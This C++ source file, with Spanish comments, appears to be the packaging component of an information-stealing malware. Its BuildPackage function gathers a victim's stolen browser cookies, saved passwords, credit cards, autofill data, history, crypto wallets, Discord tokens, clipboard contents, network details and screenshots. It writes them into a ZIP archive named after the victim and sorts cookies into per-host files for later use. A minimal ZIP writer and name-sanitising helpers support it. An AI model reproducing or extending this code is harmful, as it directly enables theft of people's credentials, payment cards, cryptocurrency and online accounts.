#include "package.h"
#include "report.h"
#include "sysinfo.h"
#include "geo.h"
#include <cstdint>
#include <map>

std::string SafeName(const std::string& s) {
    std::string o;
    for (unsigned char c : s) {
        if ((c >= 'a' && c <= 'z') || (c >= 'A' && c <= 'Z') || (c >= '0' && c <= '9')
            || c == '-' || c == '_' || c == '.' || c == ' ') {
            o += (char)c;
        } else if (!o.empty() && o.back() != '_') {
            o += '_';
        }
    }
    while (!o.empty() && (o.front() == ' ' || o.front() == '.')) o.erase(o.begin());
    while (!o.empty() && (o.back() == ' ' || o.back() == '.')) o.pop_back();
    if (o.empty()) o = "user";
    if (o.size() > 64) o.resize(64);
    return o;
}

static std::string SafeHost(const std::string& s) {
    std::string o;
    for (unsigned char c : s) {
        if ((c >= 'a' && c <= 'z') || (c >= 'A' && c <= 'Z') || (c >= '0' && c <= '9')
            || c == '-' || c == '_' || c == '.') {
            o += (char)c;
        } else if (!o.empty() && o.back() != '_') {
            o += '_';
        }
    }
    if (o.empty()) o = "unknown";
    if (o.size() > 96) o.resize(96);
    return o;
}

// ---- ZIP writer minimo (stored, sin compresion) ----
namespace {
uint32_t CrcTable[256];
bool CrcReady = false;

void CrcInit() {
    if (CrcReady) return;
    for (uint32_t i = 0; i < 256; i++) {
        uint32_t c = i;
        for (int k = 0; k < 8; k++) c = (c & 1) ? (0xEDB88320u ^ (c >> 1)) : (c >> 1);
        CrcTable[i] = c;
    }
    CrcReady = true;
}

uint32_t Crc32(const uint8_t* p, size_t n) {
    CrcInit();
    uint32_t c = 0xFFFFFFFFu;
    for (size_t i = 0; i < n; i++) c = CrcTable[(c ^ p[i]) & 0xFF] ^ (c >> 8);
    return c ^ 0xFFFFFFFFu;
}

struct ZipEntry {
    std::string name;
    uint32_t crc = 0;
    uint32_t size = 0;
    uint32_t localOff = 0;
};

struct ZipWriter {
    std::vector<uint8_t> out;
    std::vector<ZipEntry> entries;

    static void Put16(std::vector<uint8_t>& v, uint16_t x) {
        v.push_back((uint8_t)(x & 0xFF));
        v.push_back((uint8_t)((x >> 8) & 0xFF));
    }
    static void Put32(std::vector<uint8_t>& v, uint32_t x) {
        v.push_back((uint8_t)(x & 0xFF));
        v.push_back((uint8_t)((x >> 8) & 0xFF));
        v.push_back((uint8_t)((x >> 16) & 0xFF));
        v.push_back((uint8_t)((x >> 24) & 0xFF));
    }
    static bool NonAscii(const std::string& s) {
        for (unsigned char c : s) {
            if (c >= 0x80) return true;
        }
        return false;
    }

    void Add(const std::string& name, const uint8_t* data, size_t n) {
        ZipEntry e;
        e.name = name;
        e.size = (uint32_t)n;
        e.crc = n ? Crc32(data, n) : 0;
        e.localOff = (uint32_t)out.size();
        uint16_t flags = NonAscii(name) ? 0x0800 : 0x0000;
        // local file header
        Put32(out, 0x04034B50u);
        Put16(out, 20);
        Put16(out, flags);
        Put16(out, 0);  // stored
        Put16(out, 0);  // mod time
        Put16(out, 0x21);  // mod date (1980-01-01+)
        Put32(out, e.crc);
        Put32(out, e.size);
        Put32(out, e.size);
        Put16(out, (uint16_t)name.size());
        Put16(out, 0);
        out.insert(out.end(), name.begin(), name.end());
        if (n) out.insert(out.end(), data, data + n);
        entries.push_back(e);
    }

    void Add(const std::string& name, const std::string& s) {
        Add(name, (const uint8_t*)s.data(), s.size());
    }

    std::vector<uint8_t> Finish() {
        uint32_t centralOff = (uint32_t)out.size();
        for (auto& e : entries) {
            uint16_t flags = NonAscii(e.name) ? 0x0800 : 0x0000;
            Put32(out, 0x02014B50u);
            Put16(out, 20);
            Put16(out, 20);
            Put16(out, flags);
            Put16(out, 0);
            Put16(out, 0);
            Put16(out, 0x21);
            Put32(out, e.crc);
            Put32(out, e.size);
            Put32(out, e.size);
            Put16(out, (uint16_t)e.name.size());
            Put16(out, 0);
            Put16(out, 0);
            Put16(out, 0);
            Put16(out, 0);
            Put32(out, 0);
            Put32(out, e.localOff);
            out.insert(out.end(), e.name.begin(), e.name.end());
        }
        uint32_t centralSize = (uint32_t)out.size() - centralOff;
        Put32(out, 0x06054B50u);
        Put16(out, 0);
        Put16(out, 0);
        Put16(out, (uint16_t)entries.size());
        Put16(out, (uint16_t)entries.size());
        Put32(out, centralSize);
        Put32(out, centralOff);
        Put16(out, 0);
        return out;
    }
};
}  // namespace

// Parte Cookies.txt en archivos por host dentro de Cookies/<host>.txt.
// La linea Netscape: [httpprefix]host \t ... ; el host es el 1er campo.
static void SplitCookies(const std::string& lines, std::map<std::string, std::string>& perHost) {
    perHost.clear();
    size_t i = 0;
    while (i < lines.size()) {
        size_t j = lines.find('\n', i);
        std::string ln = (j == std::string::npos) ? lines.substr(i) : lines.substr(i, j - i);
        i = (j == std::string::npos) ? lines.size() : j + 1;
        if (ln.empty() || ln[0] == '#') continue;
        std::string body = ln;
        const char* kH = "#HttpOnly_";
        if (body.rfind(kH, 0) == 0) body = body.substr(10);
        size_t t = body.find('\t');
        std::string host = (t == std::string::npos) ? body : body.substr(0, t);
        if (host.empty()) host = "unknown";
        perHost[host] += ln + "\n";
    }
}

Package BuildPackage(const SysData& sys, const std::string& spark,
                     const std::string& clip, const std::vector<Shot>& shots,
                     const std::vector<DiscordHit>& hits, const BrowserOut& brow) {
    Package p;
    std::string user = SafeName(sys.user.empty() ? sys.host : sys.user);
    p.zipName = "[" + user + "].zip";

    ZipWriter z;
    const std::string hdrCk = "# Netscape HTTP Cookie File\n";

    for (auto& b : brow.items) {
        std::string safe = SafeName(b.name);
        std::string dir = "Browsers/" + safe + "/";
        std::string ck = hdrCk;
        if (b.nskip > 0)
            ck += "# Skipped " + std::to_string(b.nskip) + " binary values\n";
        ck += b.cookies;
        z.Add(dir + "Cookies.txt", ck);
        z.Add(dir + "Passwords.txt", b.passwords);
        z.Add(dir + "CCs.txt", b.cards);
        z.Add(dir + "Autofills.txt", b.autofill);
        z.Add(dir + "History.txt", b.history);
        z.Add(dir + "Downloads.txt", b.downloads);
        z.Add(dir + "Bookmarks.txt", b.bookmarks);
        // Carpeta Cookies: un txt por host + todas juntas en Cookies.txt
        std::map<std::string, std::string> perHost;
        SplitCookies(b.cookies, perHost);
        for (auto& kv : perHost) {
            z.Add(dir + "Cookies/" + SafeHost(kv.first) + ".txt", hdrCk + kv.second);
        }
        for (auto& w : b.wallets) {
            std::string wn = w.name;
            for (auto& c : wn) {
                if (c == '\\' || c == '/') c = '_';
            }
            z.Add(dir + "Wallets/" + wn, w.data);
        }
    }

    z.Add("Discord/Tokens.txt", BuildTokenMsg(hits));
    z.Add("Clipboard.txt", clip.empty() ? "Empty clipboard." : clip);
    z.Add("Network.txt", spark);
    for (auto& s : shots) {
        std::string fn = "screen-" + SafeName(sys.host) + "-" + std::to_string(s.idx) + ".png";
        z.Add(fn, s.png.data(), s.png.size());
    }

    p.data = z.Finish();
    return p;
}
